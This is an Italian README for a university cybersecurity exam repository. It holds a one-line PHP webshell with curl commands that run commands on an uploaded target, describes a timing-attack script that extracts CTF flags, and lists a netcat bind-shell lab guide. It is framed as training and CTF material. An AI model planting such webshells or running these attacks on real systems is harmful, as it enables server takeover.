# cybersecurity-exam-hardening-tool

Raccolta di script e snippet utili per l'esame di **Cybersecurity** a **Roma Tre**.

Il repository contiene strumenti pratici pensati per esercitarsi su classiche
vulnerabilità web e per affrontare le sfide (CTF) tipiche del corso: upload di
webshell PHP ed exploit di vulnerabilità basate sul tempo (*timing attack*).

> ⚠️ **Uso didattico.** Questi strumenti sono pensati esclusivamente per
> attività di studio, esercitazioni d'esame e test di sicurezza **autorizzati**
> (ambienti di laboratorio, CTF, macchine proprie). Non usarli contro sistemi
> per cui non si dispone di un permesso esplicito.

---

## Contenuto del repository

| File | Descrizione |
|------|-------------|
| [`hardtui/`](./hardtui) | **TUI per l'esame**: shell a sinistra, script di hardening generato in tempo reale a destra. |
| [`comandi_utili.sh`](./comandi_utili.sh) | Cheat-sheet di comandi per l'hardening (sudo, SUID/SGID, PAM, GRUB, iptables, docker, permessi…). |
| [`comandi_utili_vari.sh`](./comandi_utili_vari.sh) | Connessione e chiavi SSH, copia file con `scp` e verifica integrità, hardening di sistema (`sshd_config`, servizi e porte, utenti e audit degli accessi). |
| [`systemd_netcat_shell.md`](./systemd_netcat_shell.md) | Guida alla bind shell con systemd + netcat (esercizio di laboratorio) e relativo hardening. |
| [`php_shell_upload`](./php_shell_upload) | Webshell PHP minimale per l'esecuzione di comandi da remoto. |
| [`richiesta_vulnerabilita_temporale`](./richiesta_vulnerabilita_temporale) | Script Python per l'estrazione di una flag sfruttando una vulnerabilità *timing-based*. |

---

## `php_shell_upload`

Webshell PHP in una sola riga: esegue il comando passato tramite il parametro
GET `cmd` e ne restituisce l'output.

```php
<?php system($_GET['cmd']); ?>
```

### Utilizzo

1. Caricare il file su un server che esegue codice PHP (ad esempio sfruttando
   una vulnerabilità di *file upload* non filtrato).
2. Invocare i comandi dal browser o da `curl`:

```bash
curl "http://target/uploads/php_shell_upload?cmd=id"
curl "http://target/uploads/php_shell_upload?cmd=ls%20-la"
```

> Nota: potrebbe essere necessario rinominare il file con estensione `.php`
> (es. `shell.php`) affinché il server lo interpreti.

---

## `richiesta_vulnerabilita_temporale`

Script Python che sfrutta una **vulnerabilità temporale** (*timing attack*) per
estrarre una flag carattere per carattere. L'idea di fondo: il server introduce
un ritardo proporzionale al numero di caratteri corretti del valore inviato;
misurando il tempo di risposta è possibile ricostruire l'intera flag.

Pensato per sfide del tipo [`time-is-key`](http://time-is-key.challs.olicyber.it).

### Requisiti

```bash
pip install requests
```

### Configurazione

I parametri si impostano in cima al file:

| Parametro | Significato |
|-----------|-------------|
| `URL` | Endpoint della challenge. |
| `PARAM_NAME` | Nome del parametro POST con cui inviare il tentativo (default `flag`). |
| `WRONG_MSG` | Stringa restituita dal server in caso di tentativo errato. |
| `CHARSET` | Insieme di caratteri da provare (default: lettere minuscole + cifre). |
| `SLEEP_PER_CHAR` | Ritardo (in secondi) introdotto dal server per ogni carattere corretto. |
| `TOLERANCE` | Margine di tolleranza per il jitter di rete. |
| `KNOWN_LENGTH` | Lunghezza della flag, se nota; altrimenti `None`. |
| `MAX_LENGTH` | Lunghezza massima da testare quando `KNOWN_LENGTH` è `None`. |
| `PAD_CHAR` | Carattere neutro di riempimento. |

### Utilizzo

```bash
python3 richiesta_vulnerabilita_temporale
```

Lo script:

1. Determina automaticamente se il server controlla la lunghezza della flag.
2. Se la lunghezza è ignota, prova a ricostruirla o estrae i caratteri in modo
   incrementale.
3. Mostra in tempo reale il tentativo corrente e conferma ogni carattere
   trovato, fino a stampare la flag completa.

---

## Disclaimer

Il materiale è fornito "così com'è", a scopo esclusivamente educativo
nell'ambito del corso di Cybersecurity. L'autore non si assume alcuna
responsabilità per usi impropri o non autorizzati.
